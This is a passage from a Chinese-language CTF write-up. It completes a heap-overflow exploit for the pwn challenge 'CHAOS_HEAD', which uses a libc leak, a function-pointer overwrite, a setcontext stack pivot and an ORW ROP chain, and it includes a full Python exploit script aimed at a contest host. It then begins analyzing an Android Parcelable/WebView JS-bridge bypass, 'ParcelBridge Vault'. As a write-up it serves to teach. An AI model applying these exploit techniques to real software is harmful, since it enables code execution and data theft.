=
 re
.
search
(
rb"snapshot data: ([0-9a-f]+)"
,
 out
)

if
 
not
 m
:

 
raise
 Exception
(
"no snapshot leak"
)

leak 
=
 
bytes
.
fromhex
(
m
.
group
(
1
)
.
decode
(
)
)
```

因为该泄露是从 snapshot data 起始地址开始输出的，所以 leak 中的偏移可以直接对应到 data_addr 后方的内存布局。动调时断在 DUMP SNAPSHOT 的间接调用前，可以看到此时 RDI 为 snapshot data 地址， RAX 为 writer 对象地址，二者相减得到：

```text
writer_addr - data_addr = 0x7f0
```

而 writer 对象中 +0x40 处是 dump 函数指针， +0x48 处是输出相关指针。因此它们在泄露数据中的偏移分别为：

```text
0x7f0 + 0x40 = 0x830
0x7f0 + 0x48 = 0x838
```

所以可以通过下面的方式从泄露中取出 writer 原始函数指针以及 libc 中的 _IO_2_1_stdout_ 地址：

```python
old_fn 
=
 u64
(
leak
[
0x830
:
0x838
]
)

stdout_addr 
=
 u64
(
leak
[
0x838
:
0x840
]
)

libc_base 
=
 stdout_addr 
-
 
0x2045c0
```

其中 0x2045c0 来自附件 libc 中 _IO_2_1_stdout_ 的符号偏移。可以通过下面的命令确认：

```bash
readelf 
-Ws
 ./libc.so.6 
|
 
grep
 _IO_2_1_stdout_
```

另外，泄露数据在 0x1c0 偏移处存在一个稳定的 heap 指针。通过和 gdb 中 RDI 保存的真实 snapshot data 地址对比，可以得到：

```python
data_addr 
=
 u64
(
leak
[
0x1c0
:
0x1c8
]
)
 
+
 
0x1390

page_addr 
=
 data_addr 
-
 
0x20

writer_addr 
=
 data_addr 
+
 
0x7f0
```

这里 page_addr = data_addr - 0x20 是因为 snapshot data 前面有一段大约 0x20 字节的 page header； writer_addr = data_addr + 0x7f0 来自前面 gdb 中 RAX - RDI = 0x7f0 的调试结果。

第一阶段泄露完成后，可以得到 snapshot data 地址、 writer 地址以及 libc 基址。根据前面的调试结果， writer_addr - data_addr = 0x7f0 ，而 writer+0x40 是 DUMP SNAPSHOT 时调用的函数指针，因此该函数指针相对 data_addr 的偏移为：

```text
0x7f0 + 0x40 = 0x830
```

也就是说，只要后续通过 LOAD SNAPSHOT DATA 从 data_addr 开始写入超过 0x830 字节，就能够覆盖到 writer+0x40 。第二阶段中，先执行：

```text
LOAD SNAPSHOT CLEAR
LOAD SNAPSHOT DATA <payload>
```

其中 payload 的 0x830 偏移处写入 setcontext+0x3d ， 0x838 偏移处写入 data_addr ：

```text
payload[0x830:0x838] = setcontext + 0x3d
payload[0x838:0x840] = data_addr
```

这样再次执行 DUMP SNAPSHOT 时，程序会调用 writer 中的函数指针。由于 writer+0x40 已经被改为 setcontext+0x3d ，控制流会进入 libc 的 setcontext ，并从 data_addr 处恢复伪造的寄存器上下文，最终将栈迁移到堆上的 ROP 链。

从调试结果可以看到，第二次触发 DUMP SNAPSHOT 前， writer+0x40 已经不再是原来的 dump 函数，而是被覆盖为 libc 中的 setcontext+0x3d ；同时 writer+0x48 被覆盖为 data_addr 。这说明 LOAD SNAPSHOT DATA 的长 payload 确实越过 snapshot data 区域覆盖到了后方 writer 对象，从而完成了控制流劫持。

之所以选择 setcontext+0x3d ，是因为程序没有普通栈溢出，不能直接控制栈上的返回地址。此时已经拥有了 libc 泄露、heap 泄露、对 snapshot data 的可控写以及对 writer 函数指针的覆盖。 setcontext 会从用户提供的一块内存中恢复寄存器上下文，包括 rdi 、 rsi 、 rdx 、 rsp 、 rip 等寄存器，因此只要在 snapshot data 上伪造一个 context，就可以让程序把 rsp 迁移到堆上的 ROP 链，然后继续执行 ORW。

本题中 fake context、ROP 链、flag 字符串、read buffer 都放在同一块可控堆内存中。第二阶段 payload 以 data_addr 为基址，整体布局如下：

```text
data_addr + 0x000: fake ucontext
data_addr + 0x300: "flag\x00"
data_addr + 0x400: read buffer
data_addr + 0x500: ORW ROP chain
data_addr + 0x700: fpstate
data_addr + 0x830: 覆盖 writer+0x40 和 writer+0x48
```

构造 fake context 的关键代码如下：

```python
flag_addr 
=
 data_addr 
+
 
0x300

buf_addr 
=
 data_addr 
+
 
0x400

rop_addr 
=
 data_addr 
+
 
0x500

fpstate 
=
 data_addr 
+
 
0x700

payload 
=
 
bytearray
(
b"\x00"
 
*
 
0x830
)

def
 
w64
(
off
,
 val
)
:

 struct
.
pack_into
(
"<Q"
,
 payload
,
 off
,
 val 
&
 
0xffffffffffffffff
)

def
 
w32
(
off
,
 val
)
:

 struct
.
pack_into
(
"<I"
,
 payload
,
 off
,
 val 
&
 
0xffffffff
)

w64
(
0x68
,
 flag_addr
)
 
# rdi

w64
(
0x70
,
 
0
)
 
# rsi

w64
(
0x88
,
 
0
)
 
# rdx

w64
(
0x98
,
 
0
)
 
# rcx

w64
(
0xa0
,
 rop_addr
)
 
# rsp

w64
(
0xa8
,
 libc_base 
+
 POP_RDI
)
 
# rip

w64
(
0xe0
,
 fpstate
)
 
# fpstate

w32
(
0x1c0
,
 
0x1f80
)
 
# mxcsr

payload
[
0x300
:
0x305
]
 
=
 
b"flag\x00"
```

其中 0xa0 处控制恢复后的 rsp ，让其指向堆上的 ROP 链； 0xa8 处控制恢复后的 rip ，让其从第一个 gadget 开始执行。

由于 seccomp 禁止了 execve 和 execveat ，所以最终不能拿 shell，而是直接读 flag 文件。使用的 libc 偏移如下：

```python
STDOUT_OFF 
=
 
0x2045c0

SETCONTEXT 
=
 
0x4a99d

POP_RDI 
=
 
0x10f78b

POP_RSI 
=
 
0x110a7d

POP_RDX_MUL 
=
 
0xb505c

POP_RAX 
=
 
0xdd237

SYSCALL_RET 
=
 
0x98fb6
```

其中 POP_RDX_MUL 对应的 gadget 不是单纯的 pop rdx; ret ，而是类似：

```text
pop rdx
xor eax, eax
pop rbx
pop r12
pop r13
pop rbp
ret
```

因此使用时需要额外补齐后面的寄存器：

```python
def
 
add_rdx
(
chain
,
 libc_base
,
 val
)
:

 chain 
+=
 
[

 libc_base 
+
 POP_RDX_MUL
,

 val
,

 
0
,

 
0
,

 
0
,

 
0
,

 
]
```

ORW 链如下：

```python
chain 
=
 
[
]

# open("flag", 0, 0)

chain 
+=
 
[

 flag_addr
,

 libc_base 
+
 POP_RSI
,

 
0
,

]

add_rdx
(
chain
,
 libc_base
,
 
0
)

chain 
+=
 
[

 libc_base 
+
 POP_RAX
,

 
2
,

 libc_base 
+
 SYSCALL_RET
,

]

# read(3, buf_addr, 0x100)

chain 
+=
 
[

 libc_base 
+
 POP_RDI
,

 
3
,

 libc_base 
+
 POP_RSI
,

 buf_addr
,

]

add_rdx
(
chain
,
 libc_base
,
 
0x100
)

chain 
+=
 
[

 libc_base 
+
 POP_RAX
,

 
0
,

 libc_base 
+
 SYSCALL_RET
,

]

# write(1, buf_addr, 0x100)

chain 
+=
 
[

 libc_base 
+
 POP_RDI
,

 
1
,

 libc_base 
+
 POP_RSI
,

 buf_addr
,

]

add_rdx
(
chain
,
 libc_base
,
 
0x100
)

chain 
+=
 
[

 libc_base 
+
 POP_RAX
,

 
1
,

 libc_base 
+
 SYSCALL_RET
,

]

# exit(0)

chain 
+=
 
[

 libc_base 
+
 POP_RDI
,

 
0
,

]

add_rdx
(
chain
,
 libc_base
,
 
0
)

chain 
+=
 
[

 libc_base 
+
 POP_RAX
,

 
60
,

 libc_base 
+
 SYSCALL_RET
,

]
```

这里默认 open("flag", 0) 返回 fd 为 3 。本地和远程环境中该假设均成立。如果远程环境中没有输出 flag，可以尝试将路径从 flag 改为 /flag ，或者将 read 的 fd 从 3 改为 4、5 进行测试。

最终将 ROP 链写入 payload，再追加对 writer 的覆盖内容：

```python
rop 
=
 
b""
.
join
(
p64
(
x
)
 
for
 x 
in
 chain
)

payload
[
0x500
:
0x500
 
+
 
len
(
rop
)
]
 
=
 rop

payload 
+=
 p64
(
libc_base 
+
 SETCONTEXT
)

payload 
+=
 p64
(
data_addr
)
```

由于前面已经填充了 0x830 字节，所以最后两句会正好落到 writer+0x40 和 writer+0x48 。此时 payload 总长度为 0x840 。

第二阶段发送流程如下：

```python
io
.
sendline
(
"LOAD SNAPSHOT CLEAR"
)

for
 part 
in
 
(
payload
[
:
0x700
]
,
 payload
[
0x700
:
]
)
:

 io
.
sendline
(
b"LOAD SNAPSHOT DATA "
 
+
 part
.
hex
(
)
.
encode
(
)
)

io
.
sendline
(
"DUMP SNAPSHOT"
)
```

这里 payload 需要分段发送。原因是 LOAD SNAPSHOT DATA 后面跟的是 hex 字符串，如果一次发送完整 payload，命令行过长时可能被截断。拆成两段发送更加稳定。再次执行 DUMP SNAPSHOT 后，完整执行流程如下：

```text
DUMP SNAPSHOT
 ↓
调用 writer+0x40
 ↓
进入 setcontext+0x3d
 ↓
从 data_addr 恢复 fake context
 ↓
rsp 迁移到 data_addr+0x500
 ↓
执行 ORW ROP
 ↓
open/read/write 输出 flag
```

本地为了确认 ORW 链没有问题，可以先创建一个假 flag：

```bash
echo
 
'FAKEFLAG{local_orw_success_test}'
 
>
 flag
```

然后运行本地 exploit。成功时能够看到 libc 基址、page/data/writer 地址、writer 原函数指针和 stdout 地址，并最终读出本地假 flag，说明泄露、writer 覆盖、 setcontext 栈迁移和 ORW 都已经正常工作。

```python
io 
=
 remote
(

 
"pwn-1779d6b8fe.adworld.xctf.org.cn"
,

 
9999
,

 ssl
=
True

)
```

```bash
python3 chaos_head_remote_ssl_exp.py 
\

 
--host
 pwn-1779d6b8fe.adworld.xctf.org.cn 
\

 
--port
 
9999
 
\

 
--ssl
```

远程返回的信息：

其中 stdout_addr - 0x2045c0 能够得到正常页对齐的 libc 基址，说明远程 libc 与附件 libc 一致。最终远程成功读取到 flag：

```text
flag{NDxAGnLVlP70vkwC4uZahmqItJjqNN52}
```

```python
#!/usr/bin/env python3

# -*- coding: utf-8 -*-

"""
CHAOS_HEAD exploit, rewritten version.
Usage:
 local: python3 chaos_head_solve_rewrite.py --local --fake
 remote: python3 chaos_head_solve_rewrite.py --host pwn-1779d6b8fe.adworld.xctf.org.cn --port 9999 --tls
 debug: python3 chaos_head_solve_rewrite.py --local --fake --pause-before-final
"""

import
 argparse

import
 os

import
 re

import
 select

import
 socket

import
 ssl

import
 struct

import
 subprocess

import
 sys

import
 time

def
 
q
(
x
:
 
int
)
 
-
>
 
bytes
:

 
return
 struct
.
pack
(
"<Q"
,
 x 
&
 
0xffffffffffffffff
)

def
 
uq
(
buf
:
 
bytes
,
 off
:
 
int
 
=
 
0
)
 
-
>
 
int
:

 
return
 struct
.
unpack_from
(
"<Q"
,
 buf
,
 off
)
[
0
]

# Offsets are for the libc bundled with the challenge.

SYM 
=
 
{

 
"stdout"
:
 
0x2045c0
,

 
"setctx_3d"
:
 
0x4a99d
,

 
"pop_rdi"
:
 
0x10f78b
,

 
"pop_rsi"
:
 
0x110a7d
,

 
"pop_rdx_pack"
:
0xb505c
,
 
# pop rdx; xor eax,eax; pop rbx; pop r12; pop r13; pop rbp; ret

 
"pop_rax"
:
 
0xdd237
,

 
"sysret"
:
 
0x98fb6
,

}

class
 
ProcIO
:

 
def
 
__init__
(
self
,
 path
:
 
str
)
:

 self
.
p 
=
 subprocess
.
Popen
(

 
[
path
]
,
 stdin
=
subprocess
.
PIPE
,
 stdout
=
subprocess
.
PIPE
,
 stderr
=
subprocess
.
PIPE
 
)

 
def
 
line
(
self
,
 data
)
:

 
if
 
isinstance
(
data
,
 
str
)
:

 data 
=
 data
.
encode
(
)

 self
.
p
.
stdin
.
write
(
data 
+
 
b"\n"
)

 self
.
p
.
stdin
.
flush
(
)

 
def
 
take
(
self
,
 timeout
=
0.25
)
 
-
>
 
bytes
:

 end 
=
 time
.
time
(
)
 
+
 timeout
 out 
=
 
bytearray
(
)

 
while
 time
.
time
(
)
 
<
 end
:

 r
,
 _
,
 _ 
=
 select
.
select
(
[
self
.
p
.
stdout
]
,
 
[
]
,
 
[
]
,
 
0.03
)

 
if
 r
:

 chunk 
=
 os
.
read
(
self
.
p
.
stdout
.
fileno
(
)
,
 
0x10000
)

 
if
 
not
 chunk
:

 
break

 out 
+=
 chunk
 
elif
 self
.
p
.
poll
(
)
 
is
 
not
 
None
:

 
break

 
return
 
bytes
(
out
)

 
def
 
finish
(
self
)
:

 
try
:

 o
,
 e 
=
 self
.
p
.
communicate
(
timeout
=
0.6
)

 
except
 subprocess
.
TimeoutExpired
:

 self
.
p
.
kill
(
)

 o
,
 e 
=
 self
.
p
.
communicate
(
)

 
return
 o
,
 e

class
 
SockIO
:

 
def
 
__init__
(
self
,
 host
:
 
str
,
 port
:
 
int
,
 use_tls
:
 
bool
)
:

 s 
=
 socket
.
create_connection
(
(
host
,
 port
)
,
 timeout
=
8
)

 
if
 use_tls
:

 ctx 
=
 ssl
.
_create_unverified_context
(
)

 s 
=
 ctx
.
wrap_socket
(
s
,
 server_hostname
=
host
)

 s
.
setblocking
(
False
)

 self
.
s 
=
 s

 
def
 
line
(
self
,
 data
)
:

 
if
 
isinstance
(
data
,
 
str
)
:

 data 
=
 data
.
encode
(
)

 self
.
s
.
sendall
(
data 
+
 
b"\n"
)

 
def
 
take
(
self
,
 timeout
=
0.25
)
 
-
>
 
bytes
:

 end 
=
 time
.
time
(
)
 
+
 timeout
 out 
=
 
bytearray
(
)

 
while
 time
.
time
(
)
 
<
 end
:

 r
,
 _
,
 _ 
=
 select
.
select
(
[
self
.
s
]
,
 
[
]
,
 
[
]
,
 
0.03
)

 
if
 
not
 r
:

 
continue

 
try
:

 chunk 
=
 self
.
s
.
recv
(
0x10000
)

 
except
 BlockingIOError
:

 
continue

 
if
 
not
 chunk
:

 
break

 out 
+=
 chunk
 
return
 
bytes
(
out
)

 
def
 
finish
(
self
)
:

 out 
=
 self
.
take
(
1.0
)

 
try
:

 self
.
s
.
close
(
)

 
except
 Exception
:

 
pass

 
return
 out
,
 
b""

def
 
tx_script
(
)
:

 s 
=
 
"A"
.
__mul__
 blocks 
=
 
[

 
[

 
"SQL CREATE TABLE t (id INT PRIMARY KEY, v INT, name TEXT);"
,

 
"BEGIN"
,
 
"SAVEPOINT"
,

 
"SQL INSERT INTO t (id,v,name) VALUES (2,-1,'%s');"
 
%
 s
(
500
)
,

 
"SAVEPOINT"
,
 
"SAVEPOINT"
,
 
"SAVEPOINT"
,
 
"BEGIN"
,

 
"SQL INSERT INTO t (id,v,name) VALUES (9,-1,'%s');"
 
%
 s
(
2000
)
,

 
"CHECKPOINT"
,
 
"CHECKPOINT"
,
 
"CHECKPOINT"
,
 
"CHECKPOINT"
,

 
"ROLLBACK"
,

 
"SQL INSERT INTO t (id,v,name) VALUES (5,-2,'%s');"
 
%
 s
(
2000
)
,

 
]
,

 
[

 
"BEGIN"
,

 
"SQL CREATE TABLE t (id INT PRIMARY KEY, v INT, name TEXT);"
,

 
"SAVEPOINT"
,

 
"SQL SELECT * FROM t ORDER BY id;"
,

 
"SQL INSERT INTO t (id,v,name) VALUES (6,-2,'A');"
,

 
"BEGIN"
,
 
"SAVEPOINT"
,
 
"ROLLBACK"
,

 
"BEGIN"
,
 
"BEGIN"
,
 
"ROLLBACK"
,

 
"SQL INSERT INTO t (id,v,name) VALUES (3,-2,'%s');"
 
%
 s
(
500
)
,

 
"CHECKPOINT"
,

 
"SQL DELETE FROM t WHERE id = 6;"
,

 
"CHECKPOINT"
,

 
"BEGIN"
,

 
"SQL INSERT INTO t (id,v,name) VALUES (8,-2,'');"
,

 
"CHECKPOINT"
,

 
"COMMIT"
,

 
]
,

 
[

 
'SCRIPT a="'
 
+
 
(
"B"
 
*
 
256
)
 
+
 
'"'
,

 
"LOAD SNAPSHOT OPEN"
,

 
"LOAD SNAPSHOT DATA 4142434445464748"
,

 
"SQL INSERT INTO t (id,v,name) VALUES (8,-2,'');"
,

 
"DUMP SNAPSHOT"
,

 
]
,

 
]

 ans 
=
 
[
]

 
for
 part 
in
 blocks
:

 ans
.
extend
(
part
)

 
return
 ans

def
 
first_round
(
io
)
:

 transcript 
=
 
bytearray
(
)

 
for
 cmd 
in
 tx_script
(
)
:

 io
.
line
(
cmd
)

 time
.
sleep
(
0.006
)

 transcript 
+=
 io
.
take
(
0.02
)

 transcript 
+=
 io
.
take
(
0.9
)

 found 
=
 re
.
search
(
rb"snapshot data: ([0-9a-f]+)"
,
 
bytes
(
transcript
)
)

 
if
 
not
 found
:

 sys
.
stderr
.
write
(
bytes
(
transcript
)
[
-
1800
:
]
.
decode
(
"latin1"
,
 
"replace"
)
 
+
 
"\n"
)

 
raise
 RuntimeError
(
"snapshot leak not found"
)

 blob 
=
 
bytes
.
fromhex
(
found
.
group
(
1
)
.
decode
(
)
)

 
if
 
len
(
blob
)
 
<
 
0x840
:

 
raise
 RuntimeError
(
"leak is too short: %#x"
 
%
 
len
(
blob
)
)

 outp 
=
 uq
(
blob
,
 
0x838
)

 libc 
=
 outp 
-
 SYM
[
"stdout"
]

 data 
=
 uq
(
blob
,
 
0x1c0
)
 
+
 
0x1390

 
return
 
{

 
"libc"
:
 libc
,

 
"data"
:
 data
,

 
"page"
:
 data 
-
 
0x20
,

 
"writer"
:
 data 
+
 
0x7f0
,

 
"old_cb"
:
 uq
(
blob
,
 
0x830
)
,

 
"stdout"
:
 outp
,

 
"leak_len"
:
 
len
(
blob
)
,

 
}

def
 
rdx
(
chain
,
 base
,
 value
)
:

 chain
.
extend
(
[
base 
+
 SYM
[
"pop_rdx_pack"
]
,
 value
,
 
0
,
 
0
,
 
0
,
 
0
]
)

def
 
second_blob
(
base
:
 
int
,
 data
:
 
int
,
 path
=
b"flag\x00"
)
 
-
>
 
bytes
:

 name 
=
 data 
+
 
0x300

 buf 
=
 data 
+
 
0x400

 stk 
=
 data 
+
 
0x500

 fp 
=
 data 
+
 
0x700

 b 
=
 
bytearray
(
0x830
)

 
def
 
W
(
off
,
 value
)
:

 struct
.
pack_into
(
"<Q"
,
 b
,
 off
,
 value 
&
 
0xffffffffffffffff
)

 
def
 
D
(
off
,
 value
)
:

 struct
.
pack_into
(
"<I"
,
 b
,
 off
,
 value 
&
 
0xffffffff
)

 
# ucontext-like area consumed by setcontext+0x3d.

 W
(
0x68
,
 name
)
 
# rdi

 W
(
0x70
,
 
0
)
 
# rsi

 W
(
0x88
,
 
0
)
 
# rdx

 W
(
0x98
,
 
0
)
 
# rcx

 W
(
0xa0
,
 stk
)
 
# rsp

 W
(
0xa8
,
 base 
+
 SYM
[
"pop_rdi"
]
)
 
# rip after context restore

 W
(
0xe0
,
 fp
)
 
# fpstate

 D
(
0x1c0
,
 
0x1f80
)
 
# mxcsr

 b
[
0x300
:
0x300
 
+
 
len
(
path
)
]
 
=
 path

 chain 
=
 
[
]

 
# open(path, 0, 0)

 chain 
+=
 
[
name
,
 base 
+
 SYM
[
"pop_rsi"
]
,
 
0
]

 rdx
(
chain
,
 base
,
 
0
)

 chain 
+=
 
[
base 
+
 SYM
[
"pop_rax"
]
,
 
2
,
 base 
+
 SYM
[
"sysret"
]
]

 
# read(3, buf, 0x100)

 chain 
+=
 
[
base 
+
 SYM
[
"pop_rdi"
]
,
 
3
,
 base 
+
 SYM
[
"pop_rsi"
]
,
 buf
]

 rdx
(
chain
,
 base
,
 
0x100
)

 chain 
+=
 
[
base 
+
 SYM
[
"pop_rax"
]
,
 
0
,
 base 
+
 SYM
[
"sysret"
]
]

 
# write(1, buf, 0x100)

 chain 
+=
 
[
base 
+
 SYM
[
"pop_rdi"
]
,
 
1
,
 base 
+
 SYM
[
"pop_rsi"
]
,
 buf
]

 rdx
(
chain
,
 base
,
 
0x100
)

 chain 
+=
 
[
base 
+
 SYM
[
"pop_rax"
]
,
 
1
,
 base 
+
 SYM
[
"sysret"
]
]

 
# exit(0)

 chain 
+=
 
[
base 
+
 SYM
[
"pop_rdi"
]
,
 
0
]

 rdx
(
chain
,
 base
,
 
0
)

 chain 
+=
 
[
base 
+
 SYM
[
"pop_rax"
]
,
 
60
,
 base 
+
 SYM
[
"sysret"
]
]

 rop 
=
 
b""
.
join
(
q
(
x
)
 
for
 x 
in
 chain
)

 b
[
0x500
:
0x500
 
+
 
len
(
rop
)
]
 
=
 rop

 
# overflow from snapshot data into writer object:

 
# data+0x830 == writer+0x40, data+0x838 == writer+0x48

 b 
+=
 q
(
base 
+
 SYM
[
"setctx_3d"
]
)

 b 
+=
 q
(
data
)

 
return
 
bytes
(
b
)

def
 
solve
(
args
)
:

 
if
 args
.
fake 
and
 
not
 os
.
path
.
exists
(
"flag"
)
:

 
with
 
open
(
"flag"
,
 
"wb"
)
 
as
 f
:

 f
.
write
(
b"FAKEFLAG{local_orw_success_test}\n"
)

 
if
 args
.
host
:

 tube 
=
 SockIO
(
args
.
host
,
 args
.
port
,
 args
.
tls
)

 
else
:

 tube 
=
 ProcIO
(
args
.
binary
)

 z 
=
 first_round
(
tube
)

 
print
(
"[+] leak_len = %#x"
 
%
 z
[
"leak_len"
]
)

 
print
(
"[+] libc_base = %#x"
 
%
 z
[
"libc"
]
)

 
print
(
"[+] page/data/writer = %#x / %#x / %#x"
 
%
 
(
z
[
"page"
]
,
 z
[
"data"
]
,
 z
[
"writer"
]
)
)

 
print
(
"[+] old_cb/stdout = %#x / %#x"
 
%
 
(
z
[
"old_cb"
]
,
 z
[
"stdout"
]
)
)

 body 
=
 second_blob
(
z
[
"libc"
]
,
 z
[
"data"
]
,
 
b"/flag\x00"
 
if
 args
.
slash_flag 
else
 
b"flag\x00"
)

 
print
(
"[+] second payload = %#x"
 
%
 
len
(
body
)
)

 
print
(
"[+] setcontext target = %#x"
 
%
 
(
z
[
"libc"
]
 
+
 SYM
[
"setctx_3d"
]
)
)

 
if
 args
.
pause_before_final
:

 
input
(
"[*] attach gdb now, then press Enter ..."
)

 tube
.
line
(
"LOAD SNAPSHOT CLEAR"
)

 time
.
sleep
(
0.05
)

 tube
.
take
(
0.15
)

 
# Split to avoid overly long command line.

 
for
 piece 
in
 
(
body
[
:
0x700
]
,
 body
[
0x700
:
]
)
:

 tube
.
line
(
b"LOAD SNAPSHOT DATA "
 
+
 piece
.
hex
(
)
.
encode
(
)
)

 time
.
sleep
(
0.08
)

 tube
.
take
(
0.15
)

 tube
.
line
(
"DUMP SNAPSHOT"
)

 time
.
sleep
(
0.45
)

 out 
=
 tube
.
take
(
1.4
)

 tail
,
 err 
=
 tube
.
finish
(
)

 out 
+=
 tail

 view 
=
 out
.
replace
(
b"\x00"
,
 
b""
)

 m 
=
 re
.
search
(
rb"(?:flag|ctf|[A-Z0-9_\-]*FLAG[A-Z0-9_\-]*)\{[^}\r\n]{1,200}\}"
,
 view
,
 re
.
I
)

 
if
 m
:

 
print
(
"[+] flag = "
 
+
 m
.
group
(
0
)
.
decode
(
"latin1"
,
 
"replace"
)
)

 
else
:

 sys
.
stdout
.
buffer
.
write
(
view
)

 
if
 err
:

 sys
.
stderr
.
buffer
.
write
(
err
)

def
 
main
(
)
:

 ap 
=
 argparse
.
ArgumentParser
(
)

 ap
.
add_argument
(
"--binary"
,
 default
=
"./ok"
)

 ap
.
add_argument
(
"--host"
)

 ap
.
add_argument
(
"--port"
,
 
type
=
int
,
 default
=
9999
)

 ap
.
add_argument
(
"--tls"
,
 action
=
"store_true"
,
 
help
=
"same as ncat --ssl"
)

 ap
.
add_argument
(
"--fake"
,
 action
=
"store_true"
,
 
help
=
"create local ./flag if missing"
)

 ap
.
add_argument
(
"--slash-flag"
,
 action
=
"store_true"
,
 
help
=
"use /flag instead of flag"
)

 ap
.
add_argument
(
"--pause-before-final"
,
 action
=
"store_true"
,
 
help
=
"pause before writer overwrite, useful for gdb attach"
)

 args 
=
 ap
.
parse_args
(
)

 solve
(
args
)

if
 __name__ 
==
 
"__main__"
:

 main
(
)
```

### ParcelBridge Vault

SCTF · ParcelBridge Vault · 952 PT · Pwn 题目附件： victim.apk ，提交方式：上传 exp.apk ，平台在独立 Android 9 容器中安装并运行 victim 与选手 APK，checker 判定是否拿到 flag。

SCTF · ParcelBridge Vault · 952 PT · Pwn

题目附件： victim.apk ，提交方式：上传 exp.apk ，平台在独立 Android 9 容器中安装并运行 victim 与选手 APK，checker 判定是否拿到 flag。

0x00 题目概述 victim 是一个”金库”应用，提供 RouterActivity （exported）作为入口，通过一个 RouteSpec Parcelable 描述路由配置，最终在 WebVaultActivity 中用 WebView 加载一个 URL，并可选地注入一个名为 Vault 的 JS Bridge。flag 存放在 victim 私有目录中，只有 VaultBridge.export() 能读出来。

目标：绕过 RoutePolicy 的校验，让 victim 的 WebView 加载攻击者控制的页面，通过 JS Bridge 调用 export() 把 flag 带出来。

0x01 应用结构

```text
com.sctf.victim
├── MainActivity # 占位（LAUNCHER）
├── RouterActivity # exported，action=com.sctf.victim.OPEN
├── WebVaultActivity # WebView + JS Bridge "Vault"
├── RouteSpec # Parcelable（路由配置）
├── RouteSpecExtractor # 从 Intent extras 解析 RouteSpec
├── RoutePolicy # 路由策略校验
├── VaultBridge # JS 接口（@JavascriptInterface）
├── VaultSessionManager # 会话管理
├── VaultSession # 会话对象（trusted / sealed）
├── TokenVault # 读 flag 文件
└── ...
```

关键调用链：

```text
RouterActivity.onCreate
 → AuditTrail.fromIntent(intent)
 → TelemetrySink.record(...) # 记录审计
 → NoiseGate.isBlocked(intent) # 噪声过滤
 → RouteSpecExtractor.extract(intent) # 解析 RouteSpec Parcelable
 → RoutePolicy.accept(...) # ★ 路由策略校验
 → RouteHandoff.put(key, routeSpec) # 暂存 RouteSpec
 → startActivity(WebVaultActivity)

WebVaultActivity.onCreate
 → RouteHandoff.take(handoffKey)
 → new WebView(...)
 → if ((routeSpec.bridgeMode & 2) != 0)
 webView.addJavascriptInterface(VaultBridge, "Vault")
 → webView.loadUrl(routeSpec.url) # ★ 加载攻击者控制的 URL
```

0x02 漏洞分析

漏洞一：RouteSpec 完全由攻击者控制，无真正签名校验 RoutePolicy.accept() 检查的内容：

```java
public
 
static
 
boolean
 
accept
(
Context
 ctx
,
 
RouteSpec
 r
,
 
AuditTrail
 a
)
 
{

 
if
 
(
r 
==
 
null
 
||
 r
.
url 
==
 
null
 
||
 r
.
origin 
==
 
null
 
||
 r
.
options 
==
 
null

 
||
 
!
TRUSTED_ORIGIN
.
equals
(
r
.
origin
)
 
// origin == "https://vault.sctf.local"

 
||
 
!
r
.
options
.
getBoolean
(
"signed"
,
 
false
)
 
// options.signed == true

 
||
 
(
r
.
bridgeMode 
&
 
2
)
 
==
 
0
 
// bridgeMode 含 EXPORT 位

 
||
 r
.
sessionId 
==
 
0
 
// sessionId != 0

 
||
 r
.
proof 
==
 
null
 
||
 r
.
proof
.
length 
<
 
4
)
 
{
 
// proof 长度 >= 4

 
return
 
false
;

 
}

 
Uri
 uri 
=
 
Uri
.
parse
(
r
.
url
)
;

 
if
 
(
"http"
.
equals
(
uri
.
getScheme
(
)
)
 
&&
 uri
.
getHost
(
)
 
!=
 
null
)
 
{

 
return
 
LOCAL_HOSTS
.
contains
(
IDN
.
toASCII
(
host
)
)
 
// host ∈ {127.0.0.1, localhost}

 
&&
 port 
>=
 
1024
 
&&
 port 
<=
 
65535
;
 
// 端口范围

 
}

 
return
 
false
;

}
```

所有检查项都是 RouteSpec 的字段，而 RouteSpec 是攻击者构造的 Parcelable 。所谓的 “signed” 只是 Bundle 里的一个 boolean，”origin” 只是一个字符串，”proof” 只要 4 字节。没有任何密码学校验。

因此攻击者可以构造一个完全”合法”的 RouteSpec：

```java
r
.
origin 
=
 
"https://vault.sctf.local"
;
 
// 伪造受信来源

r
.
options
.
putBoolean
(
"signed"
,
 
true
)
;
 
// 声称已签名

r
.
bridgeMode 
=
 
2
;
 
// 开启 Bridge

r
.
url 
=
 
"http://127.0.0.1:<端口>/"
;
 
// 指向攻击者的本地 HTTP 服务

r
.
proof 
=
 
new
 
byte
[
]
{
1
,
2
,
3
,
4
}
;
 
// 4 字节占位

r
.
sessionId 
=
 
0
x1122334455667788L
;
 
// 非零
```

漏洞二：trust 判定基于 RouteSpec.origin（攻击者可控），而非实际 URL 这是 最致命的逻辑缺陷 。 VaultSession 的 trusted 字段：

```java
public
 
VaultSession
(
String
 handle
,
 
String
 origin
,
 
long
 sessionId
,
 
long
 auditNonce
)
 
{

 
.
.
.

 
this
.
trusted 
=
 
RoutePolicy
.
TRUSTED_ORIGIN
.
equals
(
origin
)
;
 
// ← 用 RouteSpec.origin 判断

}
```

而 VaultSessionManager.open(spec, nonce) 传入的 origin 就是 spec.origin （攻击者伪造的 https://vault.sctf.local ）。

也就是说：**WebView 实际加载的是攻击者的 http://127.0.0.1 页面，但会话却被标记为”受信”**——因为信任判定只看了 RouteSpec 里那个可被任意设置的字符串。WebView 的真实来源完全没参与信任决策。

export() 的四道门 拿到 flag 需要调用 VaultBridge.export(handle) ，它有四道检查：

```java
public
 
String
 
export
(
String
 handle
)
 
{

 
VaultSession
 s 
=
 
VaultSessionManager
.
get
(
handle
)
;

 
if
 
(
s 
==
 
null
)
 
return
 
"ERR_NO_SESSION"
;

 
if
 
(
!
s
.
trusted
)
 
return
 
"ERR_UNTRUSTED"
;
 
// ← 漏洞二让这一关失效

 
if
 
(
!
s
.
sealed
)
 
return
 
"ERR_UNSEALED"
;
 
// ← 需要 commit() 封印

 
if
 
(
!
"export"
.
equals
(
s
.
claims
.
get
(
"purpose"
)
)
)
 
return
 
"ERR_PURPOSE"
;

 
return
 
TokenVault
.
readToken
(
context
)
;
 
// ★ 读出 flag

}
```

trusted ：由漏洞二绕过

sealed + purpose==export ：通过 commit() 设置。 commit(handle, claims) 要求 claims 含 seal=1 & purpose=export & nonce=<正确值> ，其中 nonce = bridgeNonce(sessionId, auditNonce) ，可通过 JS Bridge 的 nonce() / 从 open() 返回值里拿到

0x03 利用链

```text
攻击者 exp APK
 │
 │ 1. 启动本地 HTTP 服务 (127.0.0.1:8765)，托管含 JS payload 的 HTML
